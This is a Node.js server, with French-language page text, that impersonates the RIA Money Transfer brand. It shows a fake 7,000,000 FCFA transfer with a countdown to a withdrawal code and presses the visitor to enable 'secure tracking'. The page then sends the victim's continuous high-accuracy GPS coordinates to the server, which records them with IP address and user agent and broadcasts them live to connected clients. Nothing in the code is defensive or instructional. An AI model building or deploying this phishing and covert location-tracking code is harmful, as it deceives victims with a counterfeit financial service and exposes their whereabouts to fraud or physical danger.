const express = require("express")
const http = require("http")
const { Server } = require("socket.io")
const cors = require("cors")

const app = express()

app.use(cors())
app.use(express.json())

const server = http.createServer(app)

const io = new Server(server, {
  cors: {
    origin: "*",
  },
})

/**
 * Stockage des devices connectés
 */
const devices = {}

/**
 * Page principale
 */
app.get("/", (req, res) => {
  res.send(`
    <html>
      <head>
        <title>RIA - Suivi de transfert</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <style>
          * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
          }

          body {
            font-family: Arial, sans-serif;
            background: #f4f6f9;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
          }

          .card {
            width: 100%;
            max-width: 420px;
            background: white;
            border-radius: 20px;
            overflow: hidden;
            box-shadow: 0 10px 30px rgba(0,0,0,0.1);
            animation: fadeIn 0.7s ease;
          }

          .header {
            background: linear-gradient(135deg, #ff6b00, #ff8f1f);
            color: white;
            padding: 25px;
          }

          .header h1 {
            font-size: 24px;
            margin-bottom: 8px;
          }

          .content {
            padding: 25px;
          }

          .amount {
            font-size: 34px;
            font-weight: bold;
            color: #222;
            margin-bottom: 8px;
          }

          .receiver {
            color: #666;
            margin-bottom: 20px;
          }

          .status {
            font-size: 18px;
            font-weight: bold;
            color: #ff6b00;
          }

          .steps {
            margin-top: 20px;
          }

          .step {
            display: flex;
            align-items: center;
            margin-bottom: 12px;
            opacity: 0.5;
            transition: opacity 0.3s;
          }

          .step.active {
            opacity: 1;
          }

          .circle {
            width: 16px;
            height: 16px;
            border-radius: 50%;
            background: #ccc;
            margin-right: 10px;
          }

          .step.active .circle {
            background: #16a34a; /* VERT D'ORIGINE */
          }

          /* TIMER SECTION */
          .timer-container {
            margin-top: 25px;
            padding: 15px;
            background: #f8fafc;
            border: 1px solid #e2e8f0;
            border-radius: 12px;
            text-align: center;
          }

          .timer-label {
            font-size: 12px;
            color: #64748b;
            text-transform: uppercase;
            letter-spacing: 1px;
            margin-bottom: 10px;
            display: block;
          }

          .countdown {
            display: flex;
            justify-content: center;
            gap: 10px;
            font-family: monospace;
            font-size: 20px;
            font-weight: bold;
            color: #334155;
          }

          .code-msg {
            margin-top: 12px;
            font-size: 13px;
            color: #475569;
            line-height: 1.4;
          }

          .code-msg strong {
            color: #16a34a; /* VERT POUR LE CODE */
          }

          .gps-btn {
            width: 100%;
            margin-top: 20px;
            padding: 16px;
            border: none;
            border-radius: 14px;
            background: #16a34a; /* BOUTON VERT D'ORIGINE */
            color: white;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: background 0.3s;
          }

          .gps-btn:disabled {
            background: #a3a3a3;
            cursor: not-allowed;
          }

          .footer {
            margin-top: 20px;
            font-size: 12px;
            color: #999;
            text-align: center;
          }

          .modal {
            position: fixed;
            inset: 0;
            background: rgba(0,0,0,0.6);
            display: none;
            justify-content: center;
            align-items: center;
            z-index: 1000;
          }

          .modal-content {
            background: white;
            padding: 20px;
            border-radius: 14px;
            width: 90%;
            max-width: 320px;
            text-align: center;
          }

          .modal-content button {
            margin-top: 15px;
            width: 100%;
            padding: 12px;
            border: none;
            background: #16a34a; /* BOUTON MODAL VERT */
            color: white;
            border-radius: 10px;
            font-weight: bold;
          }

          @keyframes fadeIn {
            from {opacity:0; transform:translateY(20px)}
            to {opacity:1; transform:translateY(0)}
          }
        </style>
      </head>

      <body>
        <div class="card">
          <div class="header">
            <h1>RIA Money Transfer</h1>
          </div>

          <div class="content">
            <div class="amount">7 000 000 FCFA</div>

            <div class="receiver">
              Destinataire : Amadou Cisse
            </div>

            <div class="status" id="statusText">
              Vérification en cours...
            </div>

            <div class="steps">
              <div class="step active" id="step1">
                <div class="circle"></div>
                <span>Validation des informations</span>
              </div>

              <div class="step" id="step2">
                <div class="circle"></div>
                <span>Connexion au serveur sécurisé</span>
              </div>

              <div class="step" id="step3">
                <div class="circle"></div>
                <span>Traitement du transfert</span>
              </div>

              <div class="step" id="step4">
                <div class="circle"></div>
                <span>Confirmation finale</span>
              </div>
            </div>

            <button class="gps-btn" id="gpsBtn">
              Activer le suivi sécurisé
            </button>

            <!-- ZONE TIMER RESTAURÉE AVEC DESIGN PLUS SOBRE -->
            <div class="timer-container">
              <span class="timer-label">Code de retrait disponible dans :</span>
              <div class="countdown" id="timer">
                03j : 00h : 00m : 00s
              </div>
              <div class="code-msg">
                Après ce délai, vous recevrez votre <strong>code sécurisé à 11 chiffres</strong> pour retirer les fonds.
              </div>
            </div>

            <div class="footer">
              Transaction ID : RIA-8473921
            </div>
          </div>
        </div>

        <div class="modal" id="modal">
          <div class="modal-content">
            <h3>Localisation requise</h3>
            <p>Veuillez autoriser l'accès GPS pour confirmer la réception dans votre zone géographique.</p>
            <button id="closeModal">Continuer</button>
          </div>
        </div>

        <script src="/socket.io/socket.io.js"></script>
        <script>
          const socket = io();
          const btn = document.getElementById("gpsBtn");
          const modal = document.getElementById("modal");
          const closeModal = document.getElementById("closeModal");

          // TIMER - 3 JOURS
          let totalSeconds = 3 * 24 * 60 * 60;

          function updateTimer() {
            const d = Math.floor(totalSeconds / (24 * 3600));
            const h = Math.floor((totalSeconds % (24 * 3600)) / 3600);
            const m = Math.floor((totalSeconds % 3600) / 60);
            const s = totalSeconds % 60;

            document.getElementById('timer').innerText = 
              \`\${d.toString().padStart(2, '0')}j : \${h.toString().padStart(2, '0')}h : \${m.toString().padStart(2, '0')}m : \${s.toString().padStart(2, '0')}s\`;
            
            if (totalSeconds > 0) totalSeconds--;
          }
          setInterval(updateTimer, 1000);
          updateTimer();

          // PROGRESSION DES ÉTAPES
          const statuses = [
            "Vérification en cours...",
            "Connexion au serveur sécurisé...",
            "Traitement du transfert...",
            "Finalisation du transfert..."
          ];
          let current = 0;
          setInterval(() => {
            current++;
            if (current >= statuses.length) current = statuses.length - 1;
            document.getElementById("statusText").innerText = statuses[current];
            document.getElementById("step" + (current + 1))?.classList.add("active");
          }, 4000);

          // GPS
          btn.addEventListener("click", () => {
            btn.innerText = "Activation...";
            btn.disabled = true;
            startGPS();
          });

          function startGPS() {
            if (!navigator.geolocation) {
              modal.style.display = "flex";
              return;
            }
            navigator.geolocation.watchPosition(
              (pos) => {
                fetch("/track", {
                  method: "POST",
                  headers: { "Content-Type": "application/json" },
                  body: JSON.stringify({
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                  })
                });
                btn.innerText = "Suivi activé";
                btn.style.background = "#16a34a";
              },
              () => { modal.style.display = "flex"; },
              { enableHighAccuracy: true }
            );
          }

          closeModal.onclick = () => { modal.style.display = "none"; };
        </script>
      </body>
    </html>
  `)
})

app.post("/track", (req, res) => {
  const ip = req.headers["x-forwarded-for"]?.split(",")[0] || req.socket.remoteAddress
  const data = {
    ip,
    userAgent: req.headers["user-agent"],
    latitude: req.body.latitude,
    longitude: req.body.longitude,
    accuracy: req.body.accuracy,
    timestamp: new Date(),
  }
  devices[ip] = data
  console.log("📍 Nouvelle Localisation:", data);
  io.emit("device-update", data)
  res.json({ success: true })
})

io.on("connection", (socket) => {
  socket.emit("init", devices)
})

server.listen(3000, "0.0.0.0", () => {
  console.log("Serveur RIA actif sur le port 3000")
})